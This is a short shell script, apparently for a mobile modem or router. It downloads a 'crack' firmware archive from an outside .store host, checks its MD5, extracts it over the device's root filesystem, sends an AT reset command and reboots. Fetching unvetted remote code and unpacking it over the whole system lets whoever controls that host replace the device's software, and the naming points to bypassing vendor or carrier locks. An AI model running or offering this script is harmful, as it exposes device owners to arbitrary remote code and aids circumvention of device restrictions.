#!/bin/sh
curl http://bjcjunjuncruz.store/onlypro/crack/mritech.tgz -o /tmp/firmware.tgz
echo "Checking hash!"
hash=$(md5sum /tmp/firmware.tgz | awk '{print $1}')
echo "$hash = 7727a553440d0eaf8ef8be225a84d913"
if [ $hash == '7727a553440d0eaf8ef8be225a84d913' ]
then
echo "Same!"
mv /etc_ro/tmp/firmware* /etc_ro/tmp/firmware.tgz
tar -zxvf /tmp/firmware.tgz -C /
at_cmd at+zreset
reboot
else
echo "Not same!"
fi
